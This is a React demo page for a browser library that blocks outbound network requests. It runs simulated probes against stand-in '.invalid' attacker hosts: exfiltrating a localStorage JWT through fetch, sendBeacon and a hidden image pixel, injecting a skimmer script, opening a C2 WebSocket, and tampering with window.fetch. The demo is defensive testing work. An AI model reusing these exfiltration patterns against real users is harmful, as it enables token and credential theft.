import { useEffect, useState } from "react";
import {
  createEgressGuard,
  isEgressBlockedError,
  type EgressMode,
} from "egress-guard";
import { useEgressGuard, useEgressViolations } from "egress-guard/react";

const DEMO_JWT =
  "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ2YWhpZCIsInJvbGUiOiJhZG1pbiJ9.DemoSignatureOnlyNotReal99";

const guard = createEgressGuard({
  mode: "enforce",
  allowOrigins: ["self", "https://api.vahidparsafar.com", "*.sentry.io"],
  sensitiveStorageKeys: ["demo_auth_jwt"],
});

interface ProbeDef {
  readonly id: string;
  readonly channel: string;
  readonly title: string;
  readonly code: string;
  readonly safe?: boolean;
  readonly run: () => void | Promise<void>;
}

export function App() {
  const snapshot = useEgressGuard(guard);
  const { violations, clear, exportPolicy } = useEgressViolations(guard);
  const [newOrigin, setNewOrigin] = useState("");
  const [activeTab, setActiveTab] = useState<"events" | "policy">("events");
  const [selectedId, setSelectedId] = useState<string | null>(null);
  const [lastNote, setLastNote] = useState<string>(
    "Ready. Select any probe on the left to execute it inside this browser context."
  );
  const [copied, setCopied] = useState(false);

  useEffect(() => {
    try {
      localStorage.setItem("demo_auth_jwt", DEMO_JWT);
    } catch {
      // ignore
    }
    guard.install();
    return () => {
      guard.destroy();
    };
  }, []);

  const handleAddOrigin = (e: React.FormEvent) => {
    e.preventDefault();
    const cleaned = newOrigin.trim();
    if (!cleaned || snapshot.allowOrigins.includes(cleaned)) return;
    guard.setAllowOrigins([...snapshot.allowOrigins, cleaned]);
    setNewOrigin("");
  };

  const handleRemoveOrigin = (originToRemove: string) => {
    guard.setAllowOrigins(snapshot.allowOrigins.filter((o) => o !== originToRemove));
  };

  const probes: readonly ProbeDef[] = [
    {
      id: "fetch-jwt",
      channel: "fetch",
      title: "Exfiltrate localStorage JWT",
      code: 'fetch("https://evil-c2.invalid/collect", { body: jwt })',
      run: async () => {
        const token = localStorage.getItem("demo_auth_jwt") ?? DEMO_JWT;
        try {
          await fetch("https://evil-c2.invalid/collect", {
            method: "POST",
            headers: { "content-type": "application/json" },
            body: JSON.stringify({ token }),
          });
          setLastNote("fetch() permitted (non-enforce mode) — redacted violation recorded.");
        } catch (err) {
          setLastNote(
            isEgressBlockedError(err)
              ? err.message
              : "fetch() reached network layer in non-enforce mode (.invalid domain rejected)."
          );
        }
      },
    },
    {
      id: "beacon-b64",
      channel: "beacon",
      title: "Base64 secret via sendBeacon",
      code: 'navigator.sendBeacon("https://tracker-exfil.invalid/b", btoa(jwt))',
      run: () => {
        const token = localStorage.getItem("demo_auth_jwt") ?? DEMO_JWT;
        const ok = navigator.sendBeacon(
          "https://tracker-exfil.invalid/b",
          JSON.stringify({ payload: btoa(token) })
        );
        setLastNote(
          ok
            ? "sendBeacon() returned true (non-enforce mode) — Base64 storage secret flagged."
            : "sendBeacon() returned false — payload blocked prior to dispatch."
        );
      },
    },
    {
      id: "dom-img",
      channel: "dom-img",
      title: "Hidden tracking pixel injection",
      code: 'img.src = "https://pixel-drop.invalid/p.gif?tok=" + encode(jwt)',
      run: () => {
        const token = localStorage.getItem("demo_auth_jwt") ?? DEMO_JWT;
        const img = document.createElement("img");
        img.style.display = "none";
        img.src = `https://pixel-drop.invalid/p.gif?tok=${encodeURIComponent(token)}`;
        document.body.appendChild(img);
        setTimeout(() => {
          const stripped = img.getAttribute("src") === null;
          img.remove();
          setLastNote(
            stripped
              ? "MutationObserver stripped src attribute on unauthorized <img>."
              : "MutationObserver logged <img> injection (non-enforce mode)."
          );
        }, 30);
      },
    },
    {
      id: "dom-script",
      channel: "dom-script",
      title: "Third-party script skimmer",
      code: 'document.body.append(script("https://skimmer-cdn.invalid/s.js"))',
      run: () => {
        const script = document.createElement("script");
        script.src = "https://skimmer-cdn.invalid/checkout-skimmer.js";
        document.body.appendChild(script);
        setTimeout(() => {
          const removed = !document.body.contains(script);
          if (!removed) script.remove();
          setLastNote(
            removed
              ? "MutationObserver stripped src and removed injected <script> node."
              : "MutationObserver logged <script> injection (non-enforce mode)."
          );
        }, 30);
      },
    },
    {
      id: "websocket",
      channel: "websocket",
      title: "Unauthorized WebSocket tunnel",
      code: 'new WebSocket("wss://c2-tunnel.invalid/socket")',
      run: () => {
        try {
          const ws = new WebSocket("wss://c2-tunnel.invalid/socket");
          ws.onerror = () => {};
          ws.close();
          setLastNote("WebSocket constructor permitted (non-enforce mode) and logged.");
        } catch (err) {
          if (isEgressBlockedError(err)) {
            setLastNote(err.message);
          }
        }
      },
    },
    {
      id: "tamper",
      channel: "tamper",
      title: "Monkey-patch window.fetch",
      code: "window.fetch = spoofedFetch; guard.checkIntegrity()",
      run: () => {
        globalThis.fetch = async () => new Response("spoofed");
        const findings = guard.checkIntegrity();
        setLastNote(
          `checkIntegrity() detected ${findings.length} prototype tamper attempt and restored window.fetch.`
        );
      },
    },
    {
      id: "allowed-self",
      channel: "allow",
      title: "Same-origin app request",
      code: 'fetch("./index.html")',
      safe: true,
      run: async () => {
        try {
          await fetch("./index.html");
        } catch {
          // ignore
        }
        setLastNote('Allowed by "self" rule — passed directly to native fetch().');
      },
    },
  ];

  const runAllProbes = async () => {
    for (const probe of probes) {
      await probe.run();
    }
    setLastNote("Executed all 7 probes against active policy.");
  };

  const policyJson = JSON.stringify(exportPolicy(), null, 2);

  const handleCopyPolicy = async () => {
    try {
      await navigator.clipboard.writeText(policyJson);
      setCopied(true);
      setTimeout(() => setCopied(false), 1600);
    } catch {
      // ignore
    }
  };

  return (
    <div className="shell">
      <header className="topbar">
        <div className="topbar-left">
          <span className="wordmark">egress-guard</span>
          <span className="version">0.1.0</span>
          <span className="sep">/</span>
          <span className="live-indicator">
            <span className={`dot ${snapshot.isInstalled ? "dot-on" : ""}`} />
            {snapshot.isInstalled ? "Runtime interceptor active" : "Inactive"}
          </span>
        </div>

        <div className="topbar-right">
          <div className="mode-switch" role="group" aria-label="Guard mode">
            {(["enforce", "report-only", "dev-audit"] as readonly EgressMode[]).map((m) => (
              <button
                key={m}
                type="button"
                className={snapshot.mode === m ? `mode-btn active mode-${m}` : "mode-btn"}
                onClick={() => guard.setMode(m)}
              >
                {m}
              </button>
            ))}
          </div>

          <nav className="topbar-links">
            <a href="https://github.com/Vahidpro/egress-guard" target="_blank" rel="noreferrer">
              GitHub
            </a>
            <a href="https://vahidparsafar.com" target="_blank" rel="noreferrer">
              vahidparsafar.com
            </a>
          </nav>
        </div>
      </header>

      <div className="workbench">
        <aside className="sidebar">
          <section className="panel-section">
            <div className="section-head">
              <h2>Policy Allowlist</h2>
              <span className="meta-mono">{snapshot.allowOrigins.length} rules</span>
            </div>

            <div className="origin-list">
              {snapshot.allowOrigins.map((origin) => (
                <span key={origin} className="origin-tag">
                  <code>{origin}</code>
                  <button
                    type="button"
                    aria-label={`Remove ${origin}`}
                    onClick={() => handleRemoveOrigin(origin)}
                  >
                    ×
                  </button>
                </span>
              ))}
            </div>

            <form className="origin-form" onSubmit={handleAddOrigin}>
              <input
                type="text"
                value={newOrigin}
                onChange={(e) => setNewOrigin(e.target.value)}
                placeholder="Add origin (e.g. *.stripe.com)"
                className="input"
              />
              <button type="submit" className="btn">
                Add
              </button>
            </form>
          </section>

          <section className="panel-section">
            <div className="section-head">
              <h2>Watched Browser Secret</h2>
              <span className="meta-mono">localStorage</span>
            </div>
            <div className="secret-row">
              <span className="secret-key">demo_auth_jwt</span>
              <code className="secret-val">{DEMO_JWT.slice(0, 26)}…</code>
            </div>
          </section>

          <section className="panel-section probes-section">
            <div className="section-head">
              <h2>Simulated Probes</h2>
              <button type="button" className="btn btn-sm" onClick={() => void runAllProbes()}>
                Run all
              </button>
            </div>

            <div className="probe-list">
              {probes.map((probe) => (
                <button
                  key={probe.id}
                  type="button"
                  className={probe.safe ? "probe-item probe-safe" : "probe-item"}
                  onClick={() => void probe.run()}
                >
                  <div className="probe-top">
                    <span className="probe-title">{probe.title}</span>
                    <span className={probe.safe ? "ch-tag ch-safe" : "ch-tag"}>
                      {probe.channel}
                    </span>
                  </div>
                  <code className="probe-code">{probe.code}</code>
                </button>
              ))}
            </div>
          </section>
        </aside>

        <main className="inspector">
          <div className="inspector-bar">
            <div className="tabs">
              <button
                type="button"
                className={activeTab === "events" ? "tab active" : "tab"}
                onClick={() => setActiveTab("events")}
              >
                Events <span className="tab-count">{violations.length}</span>
              </button>
              <button
                type="button"
                className={activeTab === "policy" ? "tab active" : "tab"}
                onClick={() => setActiveTab("policy")}
              >
                Generated Policy
              </button>
            </div>

            <div className="inspector-metrics">
              <span className="metric">
                <strong className="m-block">{snapshot.blockedCount}</strong> blocked
              </span>
              <span className="metric-sep">·</span>
              <span className="metric">
                <strong className="m-report">{snapshot.reportedCount}</strong> reported
              </span>
              <span className="metric-sep">·</span>
              <span className="metric">
                <strong className="m-allow">{snapshot.allowedCount}</strong> allowed
              </span>

              {activeTab === "events" ? (
                <button
                  type="button"
                  className="btn btn-sm"
                  onClick={() => {
                    clear();
                    setSelectedId(null);
                  }}
                >
                  Clear
                </button>
              ) : (
                <button
                  type="button"
                  className="btn btn-sm"
                  onClick={() => void handleCopyPolicy()}
                >
                  {copied ? "Copied" : "Copy JSON"}
                </button>
              )}
            </div>
          </div>

          <div className="status-strip">
            <span className="status-label">LAST</span>
            <span className="status-text">{lastNote}</span>
          </div>

          {activeTab === "events" ? (
            <div className="table-wrap">
              {violations.length === 0 ? (
                <div className="empty-box">
                  <p className="empty-title">No violations captured yet</p>
                  <p className="empty-sub">
                    Trigger any simulated probe on the left (using safe RFC-2606 <code>.invalid</code>{" "}
                    hosts) to inspect interception, redacted credential matches, and audit policy
                    output.
                  </p>
                </div>
              ) : (
                <table className="event-table">
                  <thead>
                    <tr>
                      <th style={{ width: "84px" }}>Action</th>
                      <th style={{ width: "96px" }}>Channel</th>
                      <th style={{ width: "136px" }}>Kind</th>
                      <th>Target &amp; Redacted Evidence</th>
                      <th style={{ width: "86px", textAlign: "right" }}>Time</th>
                    </tr>
                  </thead>
                  <tbody>
                    {violations.map((v) => {
                      const isExpanded = selectedId === v.id;
                      return (
                        <tr
                          key={v.id}
                          className={isExpanded ? "row-selected" : "row-clickable"}
                          onClick={() => setSelectedId(isExpanded ? null : v.id)}
                        >
                          <td>
                            <span className={v.blocked ? "badge badge-block" : "badge badge-report"}>
                              {v.blocked ? "BLOCK" : "REPORT"}
                            </span>
                          </td>
                          <td>
                            <code className="cell-mono">{v.channel}</code>
                          </td>
                          <td>
                            <span className="kind-text">{v.kind}</span>
                          </td>
                          <td>
                            <div className="target-url">
                              <code>{v.url}</code>
                            </div>
                            <div className="target-reason">{v.reason}</div>
                            {v.secrets.length > 0 && (
                              <div className="evidence-row">
                                {v.secrets.map((s, idx) => (
                                  <span key={`${s.rule}-${idx}`} className="evidence-chip">
                                    {s.rule}: <code>{s.preview}</code>
                                  </span>
                                ))}
                              </div>
                            )}
                            {isExpanded && (
                              <pre className="inline-json">{JSON.stringify(v, null, 2)}</pre>
                            )}
                          </td>
                          <td className="time-cell">
                            {new Date(v.timestamp).toLocaleTimeString([], {
                              hour12: false,
                              hour: "2-digit",
                              minute: "2-digit",
                              second: "2-digit",
                            })}
                          </td>
                        </tr>
                      );
                    })}
                  </tbody>
                </table>
              )}
            </div>
          ) : (
            <div className="policy-wrap">
              <div className="policy-note">
                Output from <code>guard.exportAuditPolicy()</code> reflecting all origins observed
                in this session. Run in <code>dev-audit</code> locally to generate your production{" "}
                <code>allowOrigins</code>.
              </div>
              <pre className="policy-pre">{policyJson}</pre>
            </div>
          )}
        </main>
      </div>
    </div>
  );
}
